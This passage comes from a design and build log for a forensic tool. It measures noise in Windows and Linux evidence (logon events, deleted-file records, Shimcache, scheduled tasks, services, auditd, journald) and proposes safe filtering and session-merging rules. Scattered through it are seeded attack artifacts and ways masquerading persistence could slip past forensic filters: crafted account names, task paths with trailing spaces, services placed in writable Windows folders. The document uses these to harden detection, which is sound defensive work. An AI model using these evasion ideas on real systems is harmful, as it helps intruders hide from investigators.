event 4648, and 4648's own Microsoft-documented schema **has no `TargetUserSid` field at all**. With
no SID, `WindowsPrincipals.Describe` (`src/ForenSight.Modules/common/WindowsPrincipals.cs:57`) falls
through its whole SID-based ladder to the last rule — `name is {Length: > 0} → "user account"` — and
reports OpenSSH's own bookkeeping as a person logging on 508 times.

The fix already has a precedent in the SAME file: `IsSessionPrincipalName` exists *specifically*
because DWM's and UMFD's 4648 records ALSO carry no SID ("Their 4648 records carry no SID at all on
the measured host, so the name is the only signal left"). `sshd_<pid>` is the third member of that
exact family — OpenSSH's own, externally documented naming convention for its per-session virtual
accounts, the same "prefer the vendor's own convention" reasoning §2b asks for. Add one regex
(`^sshd_\d+$`, case-insensitive) to the name-based branch of `Describe`.

**What must survive:** the 4 genuine `4624` type-2 interactive logons (Priyanshu at the console) and
2 `4647` logoffs stay visible — they carry no `sshd_` target name and are untouched by this change.
Any FAILED logon (`audit_result = "Audit Failure"`) is never classified regardless of account, per the
existing `PrincipalNoiseReason` guard — unaffected by this fix, verified by reading the guard, not
just by this sweep (this host has no failed sshd 4648s to test against).

**Before/after:** 528 → 20 visible.

### 7.4 (D) NTFS `$MFT` (Deleted) — 27 visible, not 4,496

As corrected above, `UserDeletionScope` already carries this from 4,496 to 27 visible (4,463 stamped
`system-noise` via its `Verdict.Hide` path, 6 via the ordinary `system-churn` temp-directory rule).
Spot-checking the hidden 4,463: 4,459 are UNLOCATED, and of those, every one carrying a non-executable,
non-document extension (`.xml`, `.json`, `.js`, `.svg`, `.inf`, `.cab`, `.ttf`, `.cti`, `.yaml`,
`.html` — 894 `.exe` and 338 `.sys` too) is present specifically because it still carries recoverable
bytes (`resident_content_base64` or `content_clusters`) and got ROUTED from `Drop` to `Hide` by the
code at `MftDeletedCollector.cs:251` rather than actually dropped — confirming the "route, don't drop"
comment there is not just a comment; nothing addressable is destroyed.

**The real gap: 14 of the 27 visible rows are `AppData\Local\Microsoft` noise that leaked past
`UserDeletionScope` entirely.** `IsPackageState` only recognizes the `AppData\Local\Packages` tree;
these 14 sit in sibling Microsoft-owned AppData trees `UserDeletionScope` never checks, and none of
its other rules (`CacheBlobName`, `RuntimeScratchName`, `StockFrameworkName`, `VendorTextFiles`) match
their shapes either:

- 9 `TokenBroker\Cache\*.tbres` (Windows account-broker cache, two names duplicated: the same file
  deleted-and-recreated)
- 3 Edge (`Cache\No_Vary_Search\journal.baj`, `User Data\lockfile`)
- 1 OneDrive setup log (`OneDrive\setup\logs\Update_...log`)

**Mechanism: CLASSIFY-AND-HIDE, reusing the mechanism already built for the OTHER two NTFS walks —
not `UserDeletionScope`'s C#.** `noise-rules.json` already carries `appstate-local-microsoft-timeline`
and `appstate-local-microsoft-usnjrnl` for exactly this path shape
(`src/ForenSight.Modules/Resources/noise-rules.json:74`), each `"sub"`-scoped so it cannot reach the
browser/shell-history modules that legitimately read the same directory. `NTFS $MFT (Deleted)` facts
carry a `path` field too (`PathFields` in `NoiseClassifier.cs` already includes it), so the fix is two
more sub-scoped rule entries (`appstate-local-microsoft-mftdeleted`, `appstate-local-google-mftdeleted`)
pointed at `"NTFS $MFT (Deleted)"` — no new C#, no touch to `UserDeletionScope` at all.

**What must survive, and does today:** `Users\Priyanshu\Desktop\file8.txt`/`file9.txt`/`file10.txt`
(the genuinely-deleted user documents) sit in the SAME 27-row visible set and are untouched by this
glob (they are under `Desktop`, not `AppData`). The 7 unlocated `.txt`/`.cmd` rows of uncertain
provenance (`credits.txt`, `hpatchmonTask.cmd`, etc.) are left alone — matching the existing accepted
tradeoff that an unlocated document extension is kept because there is no path to disambiguate it, the
same call already made and documented for `.txt`/`.cmd` generally.

**Before/after:** 27 → 13 visible.

### 7.5 (E) The Lab-tier volume modules

Each asked its own §2b question — what would an investigator actually use from *this* artifact.

**Shimcache (427 visible) and Amcache (410 visible).** Both list *every* AppCompatCache/Amcache
entry Windows itself cached, with no filtering at all — the same "list what the OS shipped" failure
CLAUDE.md names for Linux's installed-applications folder, and directly named in CLAUDE.md's own §1:
"Amcache/Shimcache (filtered to non-standard/user binaries)."

Measured, once the `path` field is normalized and grouped by the SAME stock-directory fragments
`SystemPathExclusions.WindowsFragments` already enumerates (`src/ForenSight.Modules/common/
SystemPathExclusions.cs:39` — `system32`, `syswow64`, `windowsapps`, `microsoft.net`, `systemapps`,
`uus`, plus `ProgramData\Microsoft`):

| | Visible | Stock-path (proposed classify) | Genuinely informative |
|---|---:|---:|---:|
| Shimcache | 427 | 176 | 57, **plus 194 unparsed (§7.6 defect)** |
| Amcache | 410 | 255 | 155 |

**Mechanism: CLASSIFY-AND-HIDE, not hard-exclude, and NOT `SystemPathExclusions.IsStockSystemPath`
itself** — that function is wired for hard-exclude content sweeps the operator can re-target with
`--target`, and Shimcache/Amcache have no such re-targeting concept. This is execution evidence: a
LOLBin (`powershell.exe`, `mshta.exe`, `certutil.exe`) run from `System32` is exactly what an
attacker-abuse hunt lives on, so hard-exclude is wrong here — the same reasoning that already keeps
`Windows\INF` and Defender's `\Scans` in scope elsewhere in this document. Both facts carry a `path`
field, so this is two new sub-scoped `noise-rules.json` entries (`"sub": "Shimcache"` /
`"sub": "Amcache"`) reusing `WindowsFragments`' fragment list as the glob source — no new C#.

**What must survive:** `Program Files (x86)\Microsoft` (21 Shimcache / 115 Amcache — real,
launchable, possibly-used software, the same §2b call as §7.2) is deliberately excluded from the
glob; `Users\Priyanshu` (13/16 — actual user-run executables); the one seeded `Program Files\Seed
App` row (Amcache) that stands in for "a suspect installed something"; VMware/Defender's own
binaries.

**Prefetch (358 visible, 0 hidden): reasoned about, NO CHANGE.** Each `.pf` file is naturally one row
per distinct executed program (Windows itself caps the count near ~1,024 and self-manages eviction —
there is no inflation to correct), and `PrefetchCollector` already computes `non_system_files_count`/
`non_system_files_sample` through the shared `SystemPathExclusions` exclusion set
(`src/ForenSight.Modules/windows/PrefetchCollector.cs:101`) — the exact filtered-referenced-files
intelligence CLAUDE.md asks for is already there. Clean; moved on.

**Log Integrity (188 visible, 0 hidden): reasoned about, NO CHANGE.** One row per `.evtx` channel
file, carrying chunk counts / CRC validity / dirty flags / malformed-span counts — chain-of-custody
documentation proving the parse was sound, not a signal about user intent. Its entire evidentiary
value is being EXHAUSTIVE (every channel, parsed-or-not, accounted for); hiding any of it would
undermine the one thing this artifact exists to prove. Clean; moved on.

**Scheduled Tasks (238 visible, 0 hidden).** **231 (233 counted precisely by task-name prefix) of 238
tasks sit under `\Microsoft\...`** — Task Scheduler's own reserved namespace for Windows' built-in
maintenance tasks, the same "distro-shipped, not user-installed" shape the Linux Installed
Applications rewrite already solved, transplanted onto Windows' task-path convention (a native,
OS-maintained signal, not a hand-built name list — the §2b standard).

Of those 233, `signature_status` (already computed per task by `AuthenticodeVerifier`,
`src/ForenSight.Modules/windows/ScheduledTasksCollector.cs:156`) is `Trusted` for 90, `NotApplicable`
(no `Exec` action to check — a COM-handler-only maintenance task) for 142, and `Unreadable` for 1.
**Critically, `risk_indicator` (the masquerading signal, same file, line 178) is already non-null on
4 of the 90 `Trusted` rows** — a genuinely Microsoft-signed binary invoked from a user-writable
location, which is exactly what masquerading looks like even with a valid signature. Excluding
those 4 by signature status alone would have wrongly hidden the one thing this collector already
flags as suspicious.

**Mechanism: CLASSIFY-AND-HIDE.** A new `NoiseClassifier` method (the same shape as
`PrincipalNoiseReason`/`EngineLifecycleNoiseReason` — a `Fact`-field check, not a path glob, since the
rule depends on `task_name` prefix AND `signature_status` AND the ABSENCE of `risk_indicator`
together): hide a `\Microsoft\...` task when `signature_status` is `Trusted` or `NotApplicable` AND
`risk_indicator` is null. That is 232 of the 233 `\Microsoft` tasks (excluding the 4 flagged and the 1
`Unreadable`), 228 once the 4 masquerading candidates are held back.

**What must survive:** the 1 `Unreadable`-signature `\Microsoft` task; the 4 `\Microsoft` tasks
already flagged `risk_indicator`; all 5 non-`\Microsoft` tasks (2 seeded test fixtures, 3 real
OneDrive tasks — user-installed software's own scheduling, correctly kept).

**Before/after:** 238 → 10 visible.

**Persistence (Live Snapshot) (587 visible, 0 hidden).** **581 of 587 rows are `type: Service`**; only
6 are `Registry Run Key` (the classically high-signal autostart entries). Grouping the 581 services by
resolved binary directory: 189 + 129 + 81 + 14 = 413 sit in `C:\WINDOWS\system32` /
`\SystemRoot\System32` (case variants of the same path), a further ~15 in `DriverStore`/
`drivers\*.sys`/`drivers\wd` — this is, plainly, **the entire stock Windows service list**, the exact
"every service is technically persistence" version of the Linux canonical failure.

The collector, unasked, **already computes the exact discriminator needed**:
`binary_path_outside_system_dirs` (`true`/`false`) is present on every `Service` row today. Measured:
**577 of 581 are `False`; only 4 are `True`.** Reading those 4: three are Windows Defender's own
platform executables (`ProgramData\Microsoft\Windows Defender\Platform\...\MpDefenderCoreService.exe`,
`NisSrv.exe`, `MsMpEng.exe`) and the fourth is a seeded attack simulation —
`SeedOutsideSvc → C:\Users\Public\svchost-update.exe`, a service masquerading as `svchost` from a
world-writable directory. This is precisely the row a location-based rule must never eat, and it
survives automatically because the field this rule keys on is already `True` for it.

**Mechanism: CLASSIFY-AND-HIDE, zero new parsing.** A new `NoiseClassifier` method reading the
already-collected `binary_path_outside_system_dirs` field directly: hide a `Service`-type row when it
is `False`. `Registry Run Key` rows are never touched by this rule at all — they are a different
`type` value and the rule only matches `type == "Service"`.

**What must survive, and is verified by name:** all 6 `Registry Run Key` rows, including the two
seeded malicious ones (`SeedMachineTask → C:\Users\Public\svchost-update.exe`, `SeedUpdater →
C:\Users\...\AppData\Local\Temp\svchost-helper.exe`) and the legitimate `OneDrive` and
`MicrosoftEdgeAutoLaunch` entries; the 4 `binary_path_outside_system_dirs = True` services (3
Defender, 1 seeded attack).

**Before/after:** 587 → 10 visible.

### 7.6 Found while measuring — defects, not noise

**1. Logon Events: a real classification bug, covered in full in §7.3.** `WindowsPrincipals.Describe`
has a name-based fallback for exactly two account families (`DWM-`/`UMFD-`) because their 4648 records
carry no SID, but is missing the third member of that same family — OpenSSH's `sshd_<pid>` — so 508
of 528 visible Logon Events rows report a machine authenticating to itself as if a person logged on
508 times. This is not a missing noise rule; it is the SAME already-approved classify-and-hide
mechanism failing to fire because of an incomplete name match, on data this codebase's own comments
already anticipated ("the name is the only signal left").

**2. Shimcache: 194 of 427 visible rows (45%) carry a raw, unparsed, tab-separated byte blob in the
`path` field instead of a resolved path** — e.g.
`0000000c\t00130a3180fd0000\t0000000000000000\taa64\tMicrosoft.MicrosoftOfficeHub\t8wekyb3d8bbwe\t`.
This is `ShimcacheParser` (`src/ForenSight.Modules/windows/ShimcacheParser.cs`) emitting an entry
shape it does not fully decode — almost certainly a newer MSIX/package-identity AppCompatCache record
format distinct from the plain-path entries the parser was built against — and letting the
undecoded bytes stand in for `path` rather than reporting `path = null` with a disclosed reason, which
is what every other collector in this codebase does with a shape it cannot decode (the NTFS sparse-run
sentinel fix in `MftDeletedCollector` is the precedent: "same class of defect... an internal marker
escaping into a column an examiner acts on"). **Not proposed as a noise rule** — classifying it as
noise would hide a parser defect rather than surface it. This needs its own investigation (what
AppCompatCache entry shape this is, whether Windows 10 vs 11 changed the record layout Mandiant/EZ
documented) before anything is done to it; flagged here so it is not silently swept behind the toggle
by a future rule that matches on "path contains a tab."

**3. Not a defect, verified clean:** `MftDeletedCollector`'s `Drop`-with-addressable-content routing
(`MftDeletedCollector.cs:251`) was checked directly against the 4,459 unlocated hidden rows in §7.4 —
every non-document, non-executable extension present there (`.xml`/`.json`/`.js`/`.svg`/etc.) carries
either `resident_content_base64` or `content_clusters`, confirming the "route, don't drop" comment is
enforced in practice, not just asserted in a comment.

### 7.7 Build order, steps 12–18

Ordered by measured win per unit of risk — bugfixes and already-computed-field reuse first (near-zero
risk of eating evidence, since the discriminating signal already exists and was checked against real
seeded-attack rows), broad path-glob additions last. Each step is independently buildable and
verifiable on the real host per `CLAUDE.md`'s gate; none needs a Gateway Review (all are filtering/
classification changes to modules whose gateways are already approved).

| Step | Targets | Change | Where | Measured win |
|---|---|---|---|---|
| 12 | Logon Events (§7.3) | **BUILT 2026-09-06.** `sshd_<pid>` added to `WindowsPrincipals`' name-based branch, and that whole branch now fires ONLY when the record carries no SID — otherwise an attacker who names a real local account `sshd_666` would have named themselves into the hidden set | `WindowsPrincipals.cs` | 528 → 20 visible |
| 13 | Persistence (§7.5) | **BUILT 2026-09-06, CORRECTED.** The draft condition (`binary_path_outside_system_dirs == "False"`) was traced to `WindowsLiveIocParsers.IsOutsideSystemDirs` before implementing anything, per this task's mandated premise check: it only tests membership under the WHOLE `\Windows`/`\Program Files`/`\Program Files (x86)` trees, with no carve-out for `\Windows\Temp`/`\Windows\Tasks` — writable subtrees `NtfsCollectionScope` itself already treats as suspect-reachable. A service at `C:\Windows\Temp\evil.exe` reads `False` today, and the draft rule would have hidden it. New `NoiseClassifier.PersistenceServiceNoiseReason` adds `AuthenticodeVerifier.LooksUserWritable` (now `internal`, extended with `\Windows\Tasks\`) as a second condition | `NoiseClassifier.cs` (new method), `AuthenticodeVerifier.cs` (visibility + one path added) | 587 → 10 visible; regression-tested against the traced gap |
| 14 | Scheduled Tasks (§7.5) | **BUILT 2026-09-06, CORRECTED.** The draft condition (`task_name.StartsWith(@"\Microsoft\")`) was confirmed to be a bare string prefix with no namespace verification, per the same premise check: a task stored as `\Microsoft\Windows \Defender\evil` (trailing space) or carrying a literal `..` segment both satisfy it. New `NoiseClassifier.IsGenuineMicrosoftTaskPath` verifies every path segment (no leading/trailing whitespace, never `.`/`..`) before the existing `signature_status`/`risk_indicator` conditions apply | `NoiseClassifier.cs` (new method) | 238 → 12 visible (not the estimated 10 — the segment-verified check correctly excludes `MicrosoftEdgeUpdateTask*`, whose NAME merely starts with "Microsoft" without sitting in Task Scheduler's `\Microsoft\` folder); naive-prefix and segment-verified counts are IDENTICAL (231) on the measured host, so nothing genuine was rejected |
| 15 | Shimcache, Amcache (§7.5) | **BUILT 2026-09-06.** Sub-scoped `noise-rules.json` entries reusing `SystemPathExclusions.WindowsFragments`' path list | `noise-rules.json` (data only) | 427 → 254 visible (the 194-row unparsed-blob defect remains, disclosed separately, not addressed by a noise rule), 410 → 163 visible |
| 16 | `$UsnJrnl`, Timeline, `$MFT` (Deleted) (§7.1, §7.2) | **BUILT 2026-09-06, NARROWED.** Extended `ComponentDatabaseCab` to `.xml`; extended `AssetExtensions` with 7 of the plan's proposed 9 vendor-payload extensions (`.data .sig .sccd .table .pb .ttf .wav`) — DECLINED `.mof` (WMI-persistence vector this file's own `FrameworkExtensions` comment already refuses) and `.dat` (canonical `wallet.dat` extension); added a bare-language-code check, but as a closed `HashSet` of the 13 codes actually measured rather than a regex, after two broader drafts (`[a-z]{2,3}`, then `[a-z]{2}`) matched real registry hives (`SAM`, `BBI`) and an ordinary word (`go`) on the same real host | `MetadataNoiseRules.cs` (regex/set edits) | UsnJrnl 1,724 → 1,038 visible (686 hard-excluded), Timeline 1,982 → 1,828 visible (154 hard-excluded); zero SAM/BBI/config-hive rows caught (regression-tested) |
| 17 | `$UsnJrnl`, Timeline (§7.1, §7.2) | **BUILT 2026-09-06.** Sub-scoped `noise-rules.json` entries for `Windows\Prefetch`, `Windows\System32\Tasks`, `Windows\appcompat`, `ProgramData\Microsoft\Search`(+`EdgeUpdate`), `CloudStore` (`$UsnJrnl` only, per the plan) | `noise-rules.json` (data only) | UsnJrnl 1,038 → 694 visible (−344), Timeline 1,828 → 1,198 visible (−630) |
| 18 | `$UsnJrnl`/Timeline (self+vendor), `$MFT` (Deleted) (§7.1, §7.2, §7.4) | **BUILT 2026-09-06.** Extended `ServicingArtifactFilter.IsOwnArtifact` with `forensight.exe`; extended `NtfsCollectionScope.VendorPayloadTrees` with `$WinREAgent`, `System Volume Information`; added `Users\Default` as a new classify glob (Timeline); two new sub-scoped app-state rules for `$MFT` (Deleted) | `ServicingArtifactFilter.cs`, `NtfsCollectionScope.cs`, `noise-rules.json` | Timeline 1,198 → 1,160 visible (−38), MFT Deleted 27 → 13 visible (−14) |

### 7.8 Projected totals

Summed across the ten artifacts measured in this section, current visible total **6,469**:

| | A `$UsnJrnl` | B Timeline | C Logon | D MFT Del. | E (6 modules) | **Total** |
|---|---:|---:|---:|---:|---:|---:|
| Before | 1,724 | 1,982 | 528 | 27 | 2,208 | **6,469** |
| After | 583 | 1,131 | 20 | 13 | 972 | **2,719** |

**Visible rows fall ~58%, from 6,469 to about 2,719.** Of the reduction, **884 rows are HARD-EXCLUDE**
(CompDB `.xml` 360, bare language codes 325, `forensight.exe` 17, Timeline asset extensions 170,
`$WinREAgent`/SVI 12 — `facts.json`'s total drops from 26,087 to roughly 25,203) and the remaining
**~2,866 are CLASSIFY-AND-HIDE** (stay in `facts.json` in full, one click away in the report) plus the
508-row Logon Events figure, which is a bugfix to an existing classify mechanism rather than a new
rule at all. No proposal in this section drops a record on the strength of an unresolved path, and
every hard-exclude here extends a mechanism CLAUDE.md's Forensic Relevance Standard or an earlier step
in this document already approved — none introduces a new philosophical category.

**The three riskiest proposals, for a human to check first, ranked by how plausible it is that a real
row of evidence gets eaten:**

1. **Step 13, Persistence `binary_path_outside_system_dirs == False`.** The single biggest cut (577
   of 587 rows) resting on one boolean field this review did not itself re-derive from first
   principles — it trusts a value `PersistenceCollector` already computes. If that field's own logic
   has an edge case (a service whose binary path resolves oddly, a UNC path, a path with mixed
   separators), a real malicious service could silently read as `False` and disappear from view. The
   4-row sample checked here (3 Defender + 1 seeded attack) is reassuring but small; worth tracing
   `binary_path_outside_system_dirs`'s own implementation before this ships.
2. **Step 14, Scheduled Tasks `\Microsoft\` + signature.** Two independent conditions have to both
   hold for a masquerading task to stay visible (`risk_indicator` non-null) — if `AuthenticodeVerifier`
   ever fails to flag a masquerading binary sitting at a *stock-looking but not identical* path (a
   typo-squatted `\Microsoft\Windows\` sibling folder, say), this rule would hide it purely on the path
   prefix matching. The task-name check is a plain string prefix, not a verified namespace ownership
   check.
3. **Step 16/17's `noise-rules.json` glob additions (CloudStore, Search, EdgeUpdate, Prefetch/Tasks/
   appcompat duplication).** Individually well-scoped and `"sub"`-restricted, but this step adds six-
   plus new path-glob rules in one pass across three different sub-artifacts. The failure mode is not
   any single rule being wrong — each was checked against a real seeded fixture set — but the
   cumulative surface: a future path shape nobody has seeded yet (a user file that happens to land
   inside `AppData\Local\Microsoft\...` some other way) is exactly the kind of thing this whole
   document's §2a exists to keep reversible. All of them are classify, not exclude, which is the
   safety margin — but that margin depends on the report's toggle actually being checked by whoever
   reviews the case.

---

## 8. Linux — round one

**Planned 2026-09-06** against `vm-results/linux/baseline-20260906T082740Z/facts.json` — a real
elevated `full-forensic-sweep --lab` on Ubuntu 26.04 aarch64, **18,540 facts, 18,429 visible, 111
hidden**. Every number below is a `python3` pass over that exact file; the scripts are inline.
Two sub-artifacts — `Audit Log (auditd)` (6,400) and `Auth / Logons (journald)` (6,298) — are 68.5%
of the whole exhibit and carry zero hidden rows between them. That is where this round lives.
`Document Content` and `PII Hit` are out of scope (Phase 4). Nothing below needs a Gateway Review —
all seven steps are filtering/aggregation/schema changes to modules whose gateways are already
approved.

**This round found zero cases needing classify-and-hide.** Every proposal is either lossless
aggregation (one act, one row, `record_count` + every `raw_line` carried) or hard-exclude of content
with no suspect-reachable surface at all (a vendor's own image layer, a daemon's own startup banner).
Unlike the Windows round, nothing here rests on a location a suspect could plausibly have written to
— stated plainly because CLAUDE.md §2a's dividing question is supposed to produce this answer
sometimes, not just supply cover for hiding things.

### 8.1 Audit Log (auditd) — 6,400 rows, the single biggest target

**Measured composition.** `LinuxAuditCollector`'s own aggregation (`RegroupSessionEvents`, keyed on
`phase|pid|ses`) is real and partly working, but the login family is mostly NOT merging:

```python
import json, collections
audit = [d for d in json.load(open(p)) if d["SubArtifact"] == "Audit Log (auditd)"]
rt = collections.Counter(d["Fields"].get("record_types") for d in audit)
for k, c in rt.most_common(10): print(c, k)
```
```
967 USER_START
933 USER_ACCT
932 CRED_ACQ
743 USER_END, CRED_DISP
742 USER_LOGIN
704 CRED_ACQ, LOGIN, SYSCALL, PROCTITLE
320 USER_END
228 AVC, SYSCALL, PROCTITLE
176 LOGIN, SYSCALL, PROCTITLE
133 USER_ACCT, USER_START
```

**Root cause, traced not guessed.** `RegroupSessionEvents` refuses to merge a record whose `ses`
(session id) is the `4294967295` unset sentinel — correct in general, since thousands of unrelated
records share that sentinel. But tracing one pid end to end shows *why* that guard defeats the
merge for exactly the records CLAUDE.md §2c names:

```python
pid, rows = "17067", sorted((d for d in audit if d["Fields"].get("pid")=="17067"),
                             key=lambda x: x["Fields"]["timestamp_utc"])
for r in rows:
    f = r["Fields"]; print(f["timestamp_utc"], f["record_types"], "ses=", f["session_id"])
```
```
14:47:29.092  USER_LOGIN                          ses= 4294967295
14:47:29.111  USER_ACCT                           ses= 4294967295
14:47:29.112  CRED_ACQ, LOGIN, SYSCALL, PROCTITLE  ses= 4294967295
14:47:29.199  USER_START                          ses= 26
14:47:29.215  USER_END, CRED_DISP                  ses= 26
```
auditd assigns the real session id only once PAM opens it (`USER_START`); everything BEFORE that
carries the unset sentinel by construction, on every login, always. `ses` can therefore never be the
join key across the whole login — the passthrough guard fires on exactly the records that most need
merging, every time. This is why the login family sits mostly unmerged (933/967/932 solo) while a
completely different mechanism — records landing in the SAME millisecond, merged by the *first* pass
on `(timestamp, serial)` — accounts for the `CRED_ACQ, LOGIN, SYSCALL, PROCTITLE` ×704 group. Two
different merge paths are both real, and the second one just isn't reaching the login family at all.

**Mechanism, and why.** Aggregate, not filter — this is CLAUDE.md §2c's own worked example
(`USER_ACCT + CRED_ACQ + LOGIN + USER_START` = ONE login) verified on real Linux data, not asserted.
The safe key is **pid, chained by a short time gap**, not pid+day: two real logins reuse the same
kernel pid on this host, hours apart:

```python
by_pid = collections.defaultdict(list)
for d in login_phase_rows: by_pid[d["Fields"]["pid"]].append(d)
# pid 1831, 2026-09-02: two COMPLETE clean triplets, 10h24m apart, sharing the pid
#   04:35:10  USER_ACCT / CRED_ACQ,LOGIN,SYSCALL,PROCTITLE / USER_START  (ses=3)
#   14:58:43  USER_ACCT / CRED_ACQ / LOGIN,SYSCALL,PROCTITLE            (ses=3, same ses too!)
```
A naive "pid + calendar day" bucket (the idiom `AggregateSudoSessions` already uses) would silently
fuse these into one fabricated session. A **30-second chained-gap rule** (join consecutive records
for the same pid only while the gap to the next one is ≤30s) does not: every real login's internal
span tops out at **6.16s** across the whole host, and the two pid-reuse collisions are separated by
**37,413s** and **51,884s** — three orders of magnitude clear of the threshold. 1,997 of 1,999
resulting groups already fall out of a naive day-bucket; the 30s rule only changes the 2 buckets a
day-bucket would have gotten wrong, splitting them correctly. This is the premise check the build
prompt must run before writing any code: **trace at least one reused pid on the real host and confirm
the gap, don't assume pid uniqueness.**

**What must survive, named.**
- The seeded backdoor's own login records — `pid`/`account`/`executable` unchanged by a row-count
  change; verify by name (`/tmp/.systemd-helper` does not log in via auditd itself, but every SSH
  session that reaches it must remain fully attributed).
- **364 "other" rows** — `AVC, SYSCALL, PROCTITLE` (228, apparmor denials-with-context),
  `ANOM_PROMISCUOUS, SYSCALL, PROCTITLE` (22), `USER_AVC` (19), `SECCOMP` (17), `TRUSTED_APP` (13),
  and the already-merged `USER_START, USER_END` (11) / `USER_ACCT, USER_START, USER_END` (5) shapes —
  none of these match the login-phase type set and this step must not touch them.
- **1,209 logout-phase rows** (`USER_END`/`CRED_DISP`) — measured separately (below) and left alone:
  a naive pid+day bucket only saves 1,209 → 1,196, because logout records already carry a real `ses`
  and are largely pre-merged by the existing first pass. Not worth the same rework; declined.
- Both pid-reuse collisions, split correctly into 2 rows each, not fused into 1.
- Every `raw_line` (5 per merged login, in the sample above) and a `record_count` on the surviving row.

**Projected before/after**, replaying the rule over the real file:
```python
login = [d for d in audit if types_of(d) & LOGIN_TYPES and types_of(d) <= LOGIN_TYPES | {"SYSCALL","PROCTITLE"}]
logout = [d for d in audit if types_of(d) & LOGOUT_TYPES and types_of(d) <= LOGOUT_TYPES | {"SYSCALL","PROCTITLE"}]
other = [d for d in audit if d not in login and d not in logout]
# len(login)=4,827  len(logout)=1,209  len(other)=364  (sums to 6,400 exactly)
# login, chained on pid with a 30s gap -> 1,996 groups
```
**6,400 → 3,569 (−44%)**, entirely by fixing a merge that CLAUDE.md §2c already mandated and the
collector's own docstring already intended. Zero rows filtered.

### 8.2 Audit Log (auditd) — defect: the OS's own resolved username is parsed and discarded

Not noise. auditd runs in `format=enriched` on this host (`auditd.conf` says so verbatim), which
appends a second field block after an ASCII 0x1D group separator carrying auditd's OWN uid→name
resolution, done at record time on the record's own host:

```python
fffd_rows = sum(1 for d in audit if "�" in (d["Fields"].get("raw_line") or ""))
# 6,399 of 6,400 rows carry U+FFFD (0x1D read back as UTF-8 replacement); one sample:
# ...res=success'�UID="root" AUID="priyanshu"
```
The collector's separator-cut logic (`LinuxAuditCollector.cs:138`) already stops the enriched suffix
from corrupting the value it's parsing — that part is correct and verified clean (`outcome` resolves
on 6,346 of 6,400 rows; no garbage leaks into a decoded column). **The actual bug: the same
`KvRe.Matches` pass that parses the line ALSO matches `AUID="priyanshu"` and `UID="root"` as their
own key=value tokens**, immediately after the separator, and adds them to the fields dictionary under
the literal keys `"AUID"`/`"UID"` — a plain `Dictionary<string,string>` is case-sensitive by default,
so these never collide with the lowercase `auid=1000`/`uid=0` keys already populated from earlier in
the same line, and `Pick("auid")`/`Pick("uid")` never look at the uppercase pair. auditd has already
told the collector who this uid resolves to, on the correct host, at record time — CLAUDE.md §4B's
own "prefer a signal the OS already maintains" — and the collector throws it away over a case
mismatch.

**Measured impact today: small but real** — `user_account` already fills on 6,380/6,400 (99.7%) via
the existing `/etc/passwd`-on-the-scanning-host fallback, and **16 rows have a null `user_account`
with a resolvable `AUID="<name>"` sitting unused in their own `raw_line`.** The bug matters more than
16 rows suggests: `ResolveAccount` reads the SCANNING machine's `/etc/passwd`, which is only correct
because this is a live, same-host scan. A Lab-mode audit.log pulled from a **different** seized
machine and analysed on a workstation would resolve every uid against the wrong passwd file (or
fail outright) — while the enriched `AUID=`/`UID=` fields, read directly, are correct regardless of
what machine is doing the analysis. **Fix:** prefer `Pick("AUID")`/`Pick("UID")` over the local
`/etc/passwd` lookup (case-insensitive key lookup, or add the two keys explicitly) — a small change,
not a new mechanism, and it strictly increases correctness with no volume change to argue about.
Flagging this as a defect, not a noise rule: hiding it behind `noise_class` would bury a decode bug.

### 8.3 Auth / Logons (journald) — 6,298 rows, the second giant

**Measured composition:**
```python
auth = [d for d in json.load(open(p)) if d["SubArtifact"] == "Auth / Logons (journald)"]
collections.Counter(d["Fields"].get("event_type") for d in auth).most_common()
```
```
session_opened  1,613     session_closed  1,612     login_success  1,604
sudo            1,411     None               56     login_failure       2
```
`record_count` fills on exactly 1,411 rows — precisely the sudo count. `AggregateSudoSessions` and
`AggregateSameInstantEvents` are both real and both working, but neither ever reaches the
session_opened/login_success/session_closed triplet, because those three do not happen at the same
instant (`AggregateSameInstantEvents` needs an exact `(timestamp, pid)` match) and are not a sudo
elevation. **No mechanism in this file currently merges an SSH session's own lifecycle at all** —
6,298 counts 1,613 real sessions three-to-four times over.

**Root cause and the correlating key.** `pid` is present on every lifecycle row (sshd forks one
child per connection) and correlates the whole session:
```python
by_pid = collections.defaultdict(list)
for d in [x for x in auth if x["Fields"].get("process")=="sshd-session"]: by_pid[d["Fields"]["pid"]].append(d)
# 1,596 distinct pids: 1,552 hold EXACTLY 3 rows (median span 0.15s — an automated ssh <cmd>
# connect/run/disconnect), 25 hold EXACTLY 6 rows.
```
Sampling all 25 size-6 buckets: **every single one is two complete, clean, back-to-back triplets**
(`login_success, session_opened, session_closed` × 2), never a malformed single session — confirmed
by checking the exact type sequence, not just the count. One pair is 10+ hours apart, another 17+
days. This is pid reuse across separate connections over the scan's multi-week span, identical in
shape to §8.1's auditd finding. **A time-gap threshold is the wrong tool here and would actively
hurt**: 59 of the 1,552 real single-session triplets span more than 30 seconds (up to 12.7 minutes —
a real interactive session held open before disconnecting), so a gap rule would wrongly split live
evidence. The correct rule instead uses the event semantics: **`login_success` is auditd's own
unambiguous marker for the start of a new session** (it never repeats mid-session), so walking each
pid's rows in time order and starting a fresh group at every `login_success` cannot confuse a long
idle session with two reused-pid connections, because the semantics — not a timer — decide the
boundary.

**Mechanism, and why.** Aggregate (§2c: one connection's login+session-open+session-close is one
act). This reuses the exact idiom `AggregateSudoSessions` already established (a distinguished
anchor record collects its siblings), extended with a state-machine walk instead of a bucket key.

**What must survive, named.**
- The **2 `login_failure` rows** — a different `event_type`, never touched by this merge, and the
  highest-value negative-space evidence in the artifact.
- The **56 `None` rows** — messages the classifier didn't recognise, correctly kept raw per the
  collector's own stated policy; untouched because they don't carry a lifecycle `event_type` either.
- The **1,411 already-merged sudo rows** — a disjoint event_type, never entered into this merge.
- **9 orphan `session_opened`+`session_closed` pairs with no preceding `login_success`** in view (a
  polkit/su session that never logs a distinct login_success, or one truncated at the log's start) —
  kept as their own row per the state machine's own fallback, exactly like `AggregateSudoSessions`'s
  documented "an orphan open or close is KEPT... the more interesting case, not less."
- **1 `login_success`+`session_opened` pair with no close** — the log ends mid-session; kept as an
  open row, not silently completed or dropped.

**Projected before/after**, replaying the state machine over the real file:
```python
# lifecycle rows (session_opened/session_closed/login_success): 4,829
# state-machine groups (new group at every login_success, per pid): 1,613
#   shapes: 1,603 complete triplets, 9 orphan open+close, 1 orphan open-only
# total = 1,613 (merged) + 1,411 (sudo, untouched) + 56 (None) + 2 (login_failure) = 3,082
```
**6,298 → 3,082 (−51%)**, again entirely by aggregation. Zero rows filtered.

### 8.4 Podman Image Baseline — 1,335 rows, 100% visible, 0 hidden

**Measured composition:**
```python
